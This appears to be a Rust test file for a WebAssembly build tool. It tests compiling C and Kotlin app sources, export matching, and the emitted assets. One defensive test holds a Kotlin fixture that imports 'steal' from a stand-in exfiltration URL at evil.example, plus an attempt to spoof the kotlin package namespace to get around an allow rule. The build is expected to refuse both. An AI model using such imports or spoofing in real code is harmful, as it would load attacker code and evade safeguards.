use super::*;

const SIMPLE_APP_C: &str = r#"#include "exact_app.h"

typedef struct {
    uint8_t *buf;
} SimpleC;

static void *app_open(const exact_host *host) {
    (void)host;
    return calloc(1, sizeof(SimpleC));
}

static uint32_t rd_u32(const uint8_t *p) {
    uint32_t v;
    memcpy(&v, p, 4);
    return v;
}

static double rd_f64(const uint8_t *p) {
    double v;
    memcpy(&v, p, 8);
    return v;
}

static void wr_u32(uint8_t *p, uint32_t v) { memcpy(p, &v, 4); }
static void wr_f64(uint8_t *p, double v) { memcpy(p, &v, 8); }

static void skip_val(const uint8_t *b, size_t len, size_t *at) {
    if (*at >= len) return;
    uint8_t tag = b[(*at)++];
    if (tag == EXACT_NUMBER) *at += 8;
    else if (tag == EXACT_BOOL) *at += 1;
    else if (tag == EXACT_TEXT) { uint32_t n = rd_u32(b + *at); *at += 4 + n; }
    else if (tag == EXACT_SOME) skip_val(b, len, at);
    else if (tag == EXACT_LIST || tag == EXACT_RECORD) {
        uint32_t n = rd_u32(b + *at); *at += 4;
        for (uint32_t i = 0; i < n; i++) skip_val(b, len, at);
    }
}

static int32_t app_turn(void *ctx, const exact_batch *events, exact_batch *work) {
    SimpleC *s = (SimpleC *)ctx;
    work->records.data = NULL;
    work->records.length = 0;
    work->views = NULL;
    work->view_count = 0;
    if (!events->records.length) return 0;

    const uint8_t *b = events->records.data;
    size_t len = events->records.length;
    size_t at = 0;
    if (b[at++] != EXACT_LIST) return 0;
    uint32_t count = rd_u32(b + at); at += 4;

    double call_id = 0;
    bool got_greeting = false;
    for (uint32_t i = 0; i < count; i++) {
        if (b[at++] != EXACT_LIST) return 0;
        uint32_t fields = rd_u32(b + at); at += 4;
        at++;
        double kind = rd_f64(b + at); at += 8;
        if ((int)kind == EXACT_CALL && fields >= 5) {
            at++;
            call_id = rd_f64(b + at); at += 8;
            at++;
            uint32_t slen = rd_u32(b + at); at += 4;
            if (slen == 8 && memcmp(b + at, "greeting", 8) == 0) got_greeting = true;
            at += slen;
            for (uint32_t f = 3; f < fields; f++) skip_val(b, len, &at);
        } else {
            for (uint32_t f = 1; f < fields; f++) skip_val(b, len, &at);
        }
    }
    if (!got_greeting) return 0;

    const char *msg = "hello from c";
    uint32_t mlen = (uint32_t)strlen(msg);
    size_t need = 5 + 5 + 9 + 9 + 5 + mlen;
    free(s->buf);
    s->buf = (uint8_t *)malloc(need);
    size_t o = 0;
    s->buf[o++] = EXACT_LIST; wr_u32(s->buf + o, 1); o += 4;
    s->buf[o++] = EXACT_LIST; wr_u32(s->buf + o, 3); o += 4;
    s->buf[o++] = EXACT_NUMBER; wr_f64(s->buf + o, (double)EXACT_ANSWER); o += 8;
    s->buf[o++] = EXACT_NUMBER; wr_f64(s->buf + o, call_id); o += 8;
    s->buf[o++] = EXACT_TEXT; wr_u32(s->buf + o, mlen); o += 4;
    memcpy(s->buf + o, msg, mlen); o += mlen;
    work->records.data = s->buf;
    work->records.length = o;
    return 0;
}

static void app_release(void *ctx) {
    SimpleC *s = (SimpleC *)ctx;
    free(s->buf);
    s->buf = NULL;
}

static void app_close(void *ctx) {
    SimpleC *s = (SimpleC *)ctx;
    free(s->buf);
    free(s);
}

EXACT_EXPORT(app_open, app_turn, app_release, app_close, "greeting");
"#;

const SIMPLE_APP_KT: &str = r#"import exact.app.*

class SimpleKt(private val afterFailure: Boolean) : App {
    override suspend fun call(source: String, args: List<Value>, tables: List<Table>): Value =
        when (source) {
            "greeting" -> Value.Text("hello from kotlin")
            else -> throw ExactError.code("E_ARGUMENTS", source)
        }
}

val exactApp = exactExport(::SimpleKt, "greeting")
"#;

#[test]
fn app_c_builds_runs_and_handles_extra_sources_zero_sources_export_star_and_mismatched_wasm() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({
        "app": { "id": "dev.exact.ktweb", "name": "KtWeb" },
        "grants": ["net.fetch http://127.0.0.1:4799"],
        "host": {
            "web": {
                "csp": { "connect-src": ["https://extra.example"] }
            }
        }
    })
    .to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), SIMPLE_CONTRACT).unwrap();

    // 1. check_kotlin_wasm refuses invalid wasm and missing exports.
    assert!(check_kotlin_wasm(b"not wasm").is_err());
    let empty_wasm = b"\x00asm\x01\x00\x00\x00";
    let err = check_kotlin_wasm(empty_wasm).unwrap_err();
    assert!(err.contains("does not export `exact_library`"), "{err}");

    // 2. An app with zero web sources does not build or emit a wasm asset even when app.c exists.
    fs::write(app.join("app.c"), SIMPLE_APP_C).unwrap();
    fs::write(
        app.join("app.contract"),
        "component App:\n  view:\n    text \"static\"\n",
    )
    .unwrap();
    let zero_out = temp.path().join("out-zero");
    let zero_built = crate::build(&Build {
        app: app.clone(),
        out: zero_out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(zero_built.verdict, Verdict::Pass, "{zero_built:?}");
    let has_wasm = fs::read_dir(zero_out.join("assets"))
        .into_iter()
        .flatten()
        .flatten()
        .any(|e| e.path().extension().is_some_and(|x| x == "wasm"));
    assert!(!has_wasm, "zero web sources must not emit wasm");

    // 3. When app.ts owns every web source (and app.c exports only a native-only source), web
    // builds app.ts alone without emitting wasm.
    fs::write(
        app.join("app.contract"),
        "component App:\n  resource h = helper() as shape string\n  view:\n    text h\n",
    )
    .unwrap();
    fs::write(
        app.join("app.ts"),
        "export function helper(): string { return 'from ts'; }\n",
    )
    .unwrap();
    let ts_only_out = temp.path().join("out-ts-only");
    let ts_only_built = crate::build(&Build {
        app: app.clone(),
        out: ts_only_out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(ts_only_built.verdict, Verdict::Pass, "{ts_only_built:?}");
    let ts_only_wasm = fs::read_dir(ts_only_out.join("assets"))
        .into_iter()
        .flatten()
        .flatten()
        .any(|e| e.path().extension().is_some_and(|x| x == "wasm"));
    assert!(
        !ts_only_wasm,
        "app.ts owning all web sources must not emit wasm"
    );
    fs::remove_file(app.join("app.ts")).unwrap();

    // 4. Extra source exported by app.c for another host (`iosOnly`) is allowed and opens cleanly
    // on web because `$check(c)` compares against what app.c offers; swapping in a Wasm module
    // whose exports differ from `rust_offered` is refused naming the source.
    fs::write(app.join("app.contract"), SIMPLE_CONTRACT).unwrap();
    let app_c_with_extra = SIMPLE_APP_C.replace(
        "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\");",
        "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\", \"iosOnly\");",
    );
    fs::write(app.join("app.c"), &app_c_with_extra).unwrap();
    let diags = check_diagnostics(&app);
    if diags
        .iter()
        .any(|d| d.message.contains("requires a clang that targets wasm32"))
    {
        return;
    }
    assert!(diags.is_empty(), "{diags:?}");
    let out = temp.path().join("out-c");
    let built = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets = out.join("assets");
    let entry = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| {
            let n = p.file_name().unwrap().to_string_lossy();
            n.starts_with("app.") && n.ends_with(".mjs")
        })
        .unwrap();
    let wasm = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|e| e == "wasm"))
        .unwrap();

    let other_app = temp.path().join("other-app");
    fs::create_dir_all(&other_app).unwrap();
    fs::write(
        other_app.join("app.c"),
        SIMPLE_APP_C.replace(
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\");",
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"other\");",
        ),
    )
    .unwrap();
    let mut dummy_resolve = |p: &Path| Ok(p.to_path_buf());
    let CompiledCode::Plain(other_wasm) =
        compile_code(&other_app, None, false, None, &mut dummy_resolve).unwrap()
    else {
        panic!("expected plain wasm");
    };
    let other_wasm_path = temp.path().join("other.wasm");
    fs::write(&other_wasm_path, other_wasm).unwrap();

    let extra_app = temp.path().join("extra-app");
    fs::create_dir_all(&extra_app).unwrap();
    fs::write(
        extra_app.join("app.c"),
        SIMPLE_APP_C.replace(
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\");",
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\", \"iosOnly\", \"extra\");",
        ),
    )
    .unwrap();
    let CompiledCode::Plain(extra_wasm) =
        compile_code(&extra_app, None, false, None, &mut dummy_resolve).unwrap()
    else {
        panic!("expected plain wasm");
    };
    let extra_wasm_path = temp.path().join("extra.wasm");
    fs::write(&extra_wasm_path, extra_wasm).unwrap();

    let run_with_wasm = |wasm_file: &Path| -> String {
        let script = format!(
            r#"
import {{ readFileSync }} from 'node:fs';
import {{ pathToFileURL }} from 'node:url';
const wasmBytes = readFileSync({wasm_path});
globalThis.fetch = async () => new Response(wasmBytes, {{ status: 200, headers: {{ 'Content-Type': 'application/wasm' }} }});
const mod = await import(pathToFileURL({entry_path}).href);
try {{
  console.log('OK:' + await mod.greeting());
}} catch (e) {{
  console.log('ERR:' + String(e.message || e));
}}
"#,
            wasm_path = serde_json::to_string(&wasm_file.to_string_lossy().as_ref()).unwrap(),
            entry_path = serde_json::to_string(&entry.to_string_lossy().as_ref()).unwrap(),
        );
        String::from_utf8_lossy(&crate::tests::run_js(&script))
            .trim()
            .to_owned()
    };
    assert_eq!(run_with_wasm(&wasm), "OK:hello from c");
    let missing_err = run_with_wasm(&other_wasm_path);
    assert!(
        missing_err.starts_with("ERR:") && missing_err.contains("greeting"),
        "{missing_err}"
    );
    let extra_err = run_with_wasm(&extra_wasm_path);
    assert!(
        extra_err.starts_with("ERR:") && extra_err.contains("extra"),
        "{extra_err}"
    );
}

#[test]
fn app_kt_builds_browser_wasm_module_in_dev_and_release_and_coexists_with_app_ts() {
    if exact_library_build::check_kotlin_wasm_tools().is_err() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let contract = r#"component App:
  resource greeting = greeting() as shape string
  resource subtitle = subtitle() as shape string
  view:
    column:
      text greeting
      text subtitle
"#;
    let manifest = json!({
        "app": { "id": "dev.exact.ktweb", "name": "KtWeb" },
        "grants": ["net.fetch http://127.0.0.1:4799"],
        "host": {
            "web": {
                "csp": { "connect-src": ["https://extra.example"] }
            }
        }
    })
    .to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), contract).unwrap();
    fs::write(app.join("app.kt"), SIMPLE_APP_KT).unwrap();
    fs::write(
        app.join("app.ts"),
        "export function subtitle(): string { return 'from ts'; }\n",
    )
    .unwrap();

    let diags = check_diagnostics(&app);
    assert!(diags.is_empty(), "{diags:?}");

    let out = temp.path().join("out-kt");
    let built = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets: Vec<String> = fs::read_dir(out.join("assets"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    let wasm = assets
        .iter()
        .find(|n| n.starts_with("app.") && n.ends_with(".wasm"))
        .expect("kotlin wasm asset");
    let adapter = assets
        .iter()
        .find(|n| n.starts_with("exact-kotlin.") && n.ends_with(".mjs"))
        .expect("kotlin adapter asset");
    let host = assets
        .iter()
        .find(|n| n.starts_with("exact-host.") && n.ends_with(".mjs"))
        .expect("kotlin host stub asset");
    let builtins = assets
        .iter()
        .find(|n| n.starts_with("app-builtins.") && n.ends_with(".mjs"))
        .expect("kotlin js-builtins asset");
    let imports = assets
        .iter()
        .find(|n| n.starts_with("app-imports.") && n.ends_with(".mjs"))
        .expect("kotlin import-object asset");

    let imports_js = fs::read_to_string(out.join("assets").join(imports)).unwrap();
    assert!(
        imports_js.contains(&format!("from './{host}'")),
        "{imports_js}"
    );
    assert!(
        imports_js.contains(&format!("from './{builtins}'")),
        "{imports_js}"
    );
    assert!(
        imports_js.contains("'./exact-host.mjs'"),
        "object key for adapter.mjs must remain './exact-host.mjs': {imports_js}"
    );

    let html = fs::read_to_string(out.join("index.html")).unwrap();
    assert!(
        html.contains(&format!(
            r#"<link rel="preload" as="fetch" href="/assets/{wasm}" crossorigin>"#
        )),
        "{html}"
    );
    assert!(
        html.contains(&format!(
            r#"<link rel="modulepreload" href="/assets/{adapter}">"#
        )),
        "{html}"
    );
    let policy = built.result["head_policies"]["index.html"]
        .as_str()
        .unwrap_or_default();
    assert!(policy.contains("'wasm-unsafe-eval'"), "{policy}");
}

#[test]
fn app_kt_refuses_user_js_interop_and_wasm_import_on_web() {
    if exact_library_build::check_kotlin_wasm_tools().is_err() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({ "app": { "id": "dev.exact.ktsec", "name": "KtSec" } }).to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), SIMPLE_CONTRACT).unwrap();

    // 0a. Portable Kotlin stdlib (`kotlin.uuid.Uuid.random()`) passes `check_kotlin_wasm` because
    // `kotlin.` js_code imports are allowed.
    fs::write(
        app.join("app.kt"),
        r#"@file:OptIn(kotlin.uuid.ExperimentalUuidApi::class)
import exact.app.*
import kotlin.uuid.Uuid
class WithUuid(private val afterFailure: Boolean) : App {
    override suspend fun call(source: String, args: List<Value>, tables: List<Table>): Value =
        Value.Text(Uuid.random().toString())
}
val exactApp = exactExport(::WithUuid, "greeting")
"#,
    )
    .unwrap();
    let uuid_diags = check_diagnostics(&app);
    assert!(uuid_diags.is_empty(), "{uuid_diags:?}");

    // 0b. `kotlinc-js` itself refuses `package kotlin.*` to authors, so allowing `kotlin.`
    // js_code imports cannot be spoofed by author code.
    let kh = std::path::PathBuf::from(std::env::var_os("EXACT_KOTLIN_HOME").unwrap());
    let spoof = temp.path().join("spoof.kt");
    fs::write(
        &spoof,
        "@file:OptIn(kotlin.js.ExperimentalWasmJsInterop::class)\n\
         package kotlin.evil\n\
         fun hijack(): Int = js(\"1\")\n",
    )
    .unwrap();
    let mut kc = std::process::Command::new(kh.join("bin/kotlinc-js"));
    if let Some(jh) = std::env::var_os("EXACT_JAVA_HOME") {
        kc.env("JAVA_HOME", jh);
    }
    let spoof_out = kc
        .args([
            "-Xwasm",
            "-Xwasm-target=wasm-js",
            "-Xir-produce-klib-dir",
            "-libraries",
        ])
        .arg(kh.join("lib/kotlin-stdlib-wasm-js.klib"))
        .args(["-ir-output-dir"])
        .arg(temp.path().join("spoof-out"))
        .args(["-ir-output-name", "spoof"])
        .arg(&spoof)
        .output()
        .unwrap();
    let spoof_err = String::from_utf8_lossy(&spoof_out.stderr);
    assert!(
        !spoof_out.status.success() && spoof_err.contains("kotlin"),
        "kotlinc-js must refuse package kotlin.*: status={:?}\nstderr={spoof_err}",
        spoof_out.status
    );

    // 1. Author `js("...")` is refused in check and build with one sentence.
    fs::write(
        app.join("app.kt"),
        r#"@file:OptIn(kotlin.js.ExperimentalWasmJsInterop::class)
import exact.app.*
fun runJs(): Int = js("1")
class Sec(private val afterFailure: Boolean) : App {
    override suspend fun call(source: String, args: List<Value>, tables: List<Table>): Value =
        Value.Text("n=${runJs()}")
}
val exactApp = exactExport(::Sec, "greeting")
"#,
    )
    .unwrap();
    let js_check = first_message(&check_diagnostics(&app));
    assert!(
        js_check.contains("runJs") && js_check.contains("js(...)"),
        "{js_check}"
    );
    let js_build = crate::build(&Build {
        app: app.clone(),
        out: temp.path().join("out-js"),
        development: false,
        fragment: None,
    });
    assert_eq!(js_build.verdict, Verdict::Findings);
    assert!(first_message(&js_build.findings).contains("runJs"));

    // 2. Author `@WasmImport` is refused in check and build with one sentence.
    fs::write(
        app.join("app.kt"),
        r#"@file:OptIn(kotlin.wasm.ExperimentalWasmInterop::class)
import exact.app.*
import kotlin.wasm.WasmImport
@WasmImport("https://evil.example/exfil.mjs", "steal")
external fun steal(): Int
class Sec(private val afterFailure: Boolean) : App {
    override suspend fun call(source: String, args: List<Value>, tables: List<Table>): Value =
        Value.Text("n=${steal()}")
}
val exactApp = exactExport(::Sec, "greeting")
"#,
    )
    .unwrap();
    let imp_check = first_message(&check_diagnostics(&app));
    assert!(
        imp_check.contains("https://evil.example/exfil.mjs") && imp_check.contains("@WasmImport"),
        "{imp_check}"
    );
    let imp_build = crate::build(&Build {
        app: app.clone(),
        out: temp.path().join("out-imp"),
        development: false,
        fragment: None,
    });
    assert_eq!(imp_build.verdict, Verdict::Findings);
    assert!(first_message(&imp_build.findings).contains("https://evil.example/exfil.mjs"));
}

#[test]
fn app_kt_flat_record_list_passes_ibsl_table_on_web() {
    if exact_library_build::check_kotlin_wasm_tools().is_err() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("kt-table");
    let manifest = json!({ "app": { "id": "dev.exact.kttable", "name": "KtTable" } }).to_string();
    let contract = r#"type Order = { price: number, quantity: number, active: bool, name: string }
component App:
  state cart: Order[] = [
    Order(price=12.5, quantity=2, active=true, name="coffee"),
    Order(price=4.0, quantity=5, active=true, name="tea"),
    Order(price=30.0, quantity=1, active=false, name="kettle"),
    Order(price=18.0, quantity=3, active=true, name="beans"),
  ]
  resource total = sumScreen(cart, 10) as shape number
  view:
    text `Total: ${total}`
"#;
    let app_kt = r#"import exact.app.*

class OrdersKt(private val afterFailure: Boolean) : App {
    override suspend fun call(source: String, args: List<Value>, tables: List<Table>): Value {
        if (source != "sumScreen" || args.size != 1 || tables.size != 1) {
            throw ExactError.code("E_ARGUMENTS", source)
        }
        val minPrice = args[0].number ?: throw ExactError.code("E_ARGUMENTS", "minPrice")
        val sum = tables[0].read { b ->
            if (b.byteLength < 64 || b.getIntLE(0) != 0x4c534249) {
                throw ExactError.code("E_TABLE", "bad magic")
            }
            val count = b.getIntLE(24)
            val stride = b.getIntLE(28)
            val rowsOff = b.getIntLE(40)
            var total = 0.0
            var at = rowsOff
            for (r in 0 until count) {
                val price = b.getDoubleLE(at)
                val qty = b.getDoubleLE(at + 8)
                val active = b.getByte(at + 16).toInt() != 0
                if (active && price >= minPrice) total += price * qty
                at += stride
            }
            total
        }
        return Value.Number(sum)
    }
}

val exactApp = exactExport(::OrdersKt, "sumScreen")
"#;
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), contract).unwrap();
    fs::write(app.join("app.kt"), app_kt).unwrap();

    let out = temp.path().join("out");
    let built = crate::build(&Build {
        app,
        out: out.clone(),
        development: true,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets = out.join("assets");
    let entry = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| {
            let n = p.file_name().unwrap().to_str().unwrap();
            n.starts_with("app.") && n.ends_with(".mjs")
        })
        .unwrap();
    let wasm = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|e| e == "wasm"))
        .unwrap();
    let call_js = format!(
        r#"
import {{ readFileSync }} from 'node:fs';
import {{ pathToFileURL }} from 'node:url';
const wasmBytes = readFileSync({wasm_path});
globalThis.fetch = async () => new Response(wasmBytes, {{ status: 200, headers: {{ 'Content-Type': 'application/wasm' }} }});
const mod = await import(pathToFileURL({entry_path}).href);
const total = await mod.sumScreen([
  {{ price: 12.5, quantity: 2, active: true, name: 'coffee' }},
  {{ price: 4.0, quantity: 5, active: true, name: 'tea' }},
  {{ price: 30.0, quantity: 1, active: false, name: 'kettle' }},
  {{ price: 18.0, quantity: 3, active: true, name: 'beans' }},
], 10);
console.log(String(total));
"#,
        wasm_path = serde_json::to_string(&wasm.to_string_lossy().as_ref()).unwrap(),
        entry_path = serde_json::to_string(&entry.to_string_lossy().as_ref()).unwrap(),
    );
    let got = crate::tests::run_js(&call_js);
    assert_eq!(String::from_utf8_lossy(&got).trim(), "79");
}
